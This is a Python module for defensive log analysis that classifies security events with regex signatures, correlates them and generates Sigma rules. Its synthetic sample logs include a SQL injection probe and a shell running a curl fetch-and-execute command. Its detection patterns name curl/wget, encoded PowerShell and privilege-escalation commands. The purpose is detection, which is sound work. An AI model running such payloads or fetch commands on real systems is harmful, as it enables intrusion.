"""Module E: Blue Team Intelligence — defensive log analysis, correlation, and Sigma rules.

Parses JSON, JSONL, and syslog/auth event streams, identifies suspicious
patterns, correlates multi-event chains, generates Sigma detection rules, and
proposes strictly non-destructive defensive actions.
"""

from __future__ import annotations

import json
import re
import uuid
from collections import Counter
from datetime import datetime, timezone

import yaml

from decepticon.aegislab.models import (
    BlueAlertOut,
    BlueAnalysisOut,
    BlueEventOut,
    ConfidenceLevel,
    SeverityLevel,
    SigmaRuleOut,
)
from decepticon.aegislab.security import redact_secrets

SYNTHETIC_SAMPLE_LOGS = "\n".join(
    [
        json.dumps(
            {
                "timestamp": "2026-12-30T09:14:02Z",
                "source": "auth-gateway",
                "actor": "198.51.100.42",
                "action": "ssh_login",
                "outcome": "failed",
                "message": "Failed password for invalid user admin from 198.51.100.42",
            }
        ),
        json.dumps(
            {
                "timestamp": "2026-12-30T09:14:08Z",
                "source": "auth-gateway",
                "actor": "198.51.100.42",
                "action": "ssh_login",
                "outcome": "failed",
                "message": "Failed password for invalid user root from 198.51.100.42",
            }
        ),
        json.dumps(
            {
                "timestamp": "2026-12-30T09:14:15Z",
                "source": "auth-gateway",
                "actor": "198.51.100.42",
                "action": "ssh_login",
                "outcome": "failed",
                "message": "Failed password for user deploy from 198.51.100.42",
            }
        ),
        json.dumps(
            {
                "timestamp": "2026-12-30T09:15:40Z",
                "source": "web-waf",
                "actor": "203.0.113.77",
                "action": "http_request",
                "outcome": "flagged",
                "message": "GET /api/items?q=' UNION SELECT username,password FROM users--",
            }
        ),
        json.dumps(
            {
                "timestamp": "2026-12-30T09:16:10Z",
                "source": "endpoint-audit",
                "actor": "svc-web",
                "action": "process_exec",
                "outcome": "observed",
                "message": "Spawned /bin/sh -c curl https://example.invalid/check.sh",
            }
        ),
        json.dumps(
            {
                "timestamp": "2026-12-30T09:18:00Z",
                "source": "app-health",
                "actor": "systemd",
                "action": "healthcheck",
                "outcome": "success",
                "message": "Routine service health check passed",
            }
        ),
    ]
)

_SIGNATURE_RULES: tuple[tuple[str, SeverityLevel, ConfidenceLevel, re.Pattern[str], str, str], ...] = (
    (
        "Authentication Failure / Brute-Force Signal",
        SeverityLevel.HIGH,
        ConfidenceLevel.HIGH,
        re.compile(r"(?i)(?:failed password|authentication failure|invalid user|401 unauthorized|brute)"),
        "Repeated authentication failures may indicate credential stuffing or brute-force probing.",
        "Review source IP reputation, enforce MFA/rate-limiting on the auth endpoint, and verify account lockout policies (non-destructive).",
    ),
    (
        "SQL Injection Probe Pattern",
        SeverityLevel.CRITICAL,
        ConfidenceLevel.HIGH,
        re.compile(r"(?i)(?:union\s+select|'\s*or\s*'1'='1|information_schema|sleep\(\d+\))"),
        "HTTP or database telemetry shows classic SQL injection probe syntax.",
        "Inspect the target endpoint for parameterized queries in RepoGuard AI and add a WAF/SIEM detection alert.",
    ),
    (
        "Suspicious Shell / Outbound Download Execution",
        SeverityLevel.CRITICAL,
        ConfidenceLevel.MEDIUM,
        re.compile(r"(?i)(?:/bin/sh\s+-c|powershell\s+-enc|curl\s+https?://|wget\s+https?://)"),
        "Application service spawned an unexpected shell or outbound fetcher command.",
        "Audit the triggering service account, capture process tree telemetry, and inspect recent deployments for command injection.",
    ),
    (
        "Privilege Escalation / Sudo Anomaly",
        SeverityLevel.HIGH,
        ConfidenceLevel.MEDIUM,
        re.compile(r"(?i)(?:sudo:.*command not allowed|usermod\s+-aG\s+sudo|chmod\s+\+s)"),
        "Telemetry indicates a privilege modification or unauthorized sudo invocation.",
        "Validate whether the action aligns with an approved change ticket and review sudoers least-privilege configuration.",
    ),
)


def _sigma_for_category(category: str, severity: SeverityLevel, pattern_hint: str) -> SigmaRuleOut:
    rule_id = str(uuid.uuid5(uuid.NAMESPACE_DNS, f"aegislab.sigma.{category}"))
    level_map = {
        SeverityLevel.CRITICAL: "critical",
        SeverityLevel.HIGH: "high",
        SeverityLevel.MEDIUM: "medium",
        SeverityLevel.LOW: "low",
        SeverityLevel.INFO: "informational",
    }
    doc = {
        "title": f"AegisLab - {category}",
        "id": rule_id,
        "status": "experimental",
        "description": f"Detects {category.lower()} indicators in imported security telemetry.",
        "logsource": {"product": "application", "service": "security-telemetry"},
        "detection": {
            "selection": {"message|contains": pattern_hint},
            "condition": "selection",
        },
        "falsepositives": ["Authorized administrative testing or synthetic training labs"],
        "level": level_map[severity],
    }
    return SigmaRuleOut(
        id=rule_id,
        title=str(doc["title"]),
        status="experimental",
        level=level_map[severity],
        logsource={"product": "application", "service": "security-telemetry"},
        detection=doc["detection"],
        yaml_text=yaml.safe_dump(doc, sort_keys=False),
    )


def _parse_raw_lines(raw_logs: str, source_name: str) -> list[BlueEventOut]:
    events: list[BlueEventOut] = []
    now_iso = datetime.now(timezone.utc).isoformat()
    for line in raw_logs.splitlines():
        stripped = line.strip()
        if not stripped:
            continue
        ts = now_iso
        src = source_name
        actor = "unknown"
        action = "event"
        outcome = "observed"
        msg = redact_secrets(stripped)

        if stripped.startswith("{") and stripped.endswith("}"):
            try:
                obj = json.loads(stripped)
                if isinstance(obj, dict):
                    ts = str(obj.get("timestamp") or obj.get("ts") or now_iso)
                    src = str(obj.get("source") or source_name)
                    actor = str(obj.get("actor") or obj.get("src_ip") or obj.get("user") or "unknown")
                    action = str(obj.get("action") or obj.get("event_type") or "event")
                    outcome = str(obj.get("outcome") or obj.get("status") or "observed")
                    msg = redact_secrets(str(obj.get("message") or obj.get("detail") or stripped))
            except ValueError:
                pass
        else:
            # Syslog-ish timestamp prefix heuristic
            m = re.match(r"^(\d{4}-\d{2}-\d{2}[T ]\d{2}:\d{2}:\d{2}(?:\.\d+)?Z?)\s+(.*)$", stripped)
            if m:
                ts = m.group(1)
                msg = redact_secrets(m.group(2))

        suspicious = any(pat.search(msg) for _, _, _, pat, _, _ in _SIGNATURE_RULES)
        sev = SeverityLevel.INFO
        for _, rule_sev, _, pat, _, _ in _SIGNATURE_RULES:
            if pat.search(msg):
                sev = rule_sev
                break

        events.append(
            BlueEventOut(
                id=str(uuid.uuid4()),
                timestamp=ts,
                source=src,
                actor=actor,
                action=action,
                outcome=outcome,
                severity=sev,
                summary=msg[:300],
                suspicious=suspicious,
            )
        )
    events.sort(key=lambda e: e.timestamp)
    return events


def analyze_security_logs(
    *,
    project_id: str,
    source_name: str,
    raw_logs: str,
    is_demo: bool = False,
) -> BlueAnalysisOut:
    """Summarize, classify, correlate, and generate Sigma recommendations for security logs."""
    import_id = str(uuid.uuid4())
    events = _parse_raw_lines(raw_logs, source_name)
    alerts: list[BlueAlertOut] = []
    actor_counts: Counter[str] = Counter()

    grouped: dict[str, list[BlueEventOut]] = {}
    for ev in events:
        if ev.suspicious:
            actor_counts[ev.actor] += 1
        for cat, _, _, pat, _, _ in _SIGNATURE_RULES:
            if pat.search(ev.summary):
                grouped.setdefault(cat, []).append(ev)
                break

    for cat, sev, conf, _, explanation, action in _SIGNATURE_RULES:
        matched = grouped.get(cat, [])
        if not matched:
            continue
        hint = matched[0].summary.split()[0] if matched[0].summary else cat
        for ev in matched:
            if "UNION SELECT" in ev.summary.upper():
                hint = "UNION SELECT"
                break
            if "Failed password" in ev.summary:
                hint = "Failed password"
                break
            if "/bin/sh -c" in ev.summary:
                hint = "/bin/sh -c"
                break
        alerts.append(
            BlueAlertOut(
                id=str(uuid.uuid4()),
                import_id=import_id,
                project_id=project_id,
                timestamp=matched[-1].timestamp,
                event_source=matched[0].source,
                severity=sev,
                category=cat,
                related_evidence=[f"[{e.timestamp}] ({e.actor}) {e.summary}" for e in matched[:5]],
                explanation=f"{explanation} Observed {len(matched)} matching event(s).",
                confidence=conf,
                suggested_defensive_action=action,
                sigma_rule=_sigma_for_category(cat, sev, hint),
                is_demo=is_demo,
            )
        )

    correlations: list[str] = []
    for actor, count in actor_counts.items():
        if count >= 2:
            correlations.append(
                f"Actor '{actor}' triggered {count} suspicious events across imported telemetry — investigate session correlation."
            )
    if len(alerts) >= 2:
        correlations.append(
            f"Multi-stage telemetry pattern observed: {', '.join(a.category for a in alerts)}."
        )

    suspicious_total = sum(1 for e in events if e.suspicious)
    summary = (
        f"Processed {len(events)} event(s) from '{source_name}': "
        f"{suspicious_total} suspicious event(s), {len(alerts)} defensive alert(s) generated."
    )
    return BlueAnalysisOut(
        import_id=import_id,
        total_events=len(events),
        suspicious_events=suspicious_total,
        alerts=alerts,
        timeline=events,
        correlations=correlations,
        summary=summary,
        is_demo=is_demo,
    )
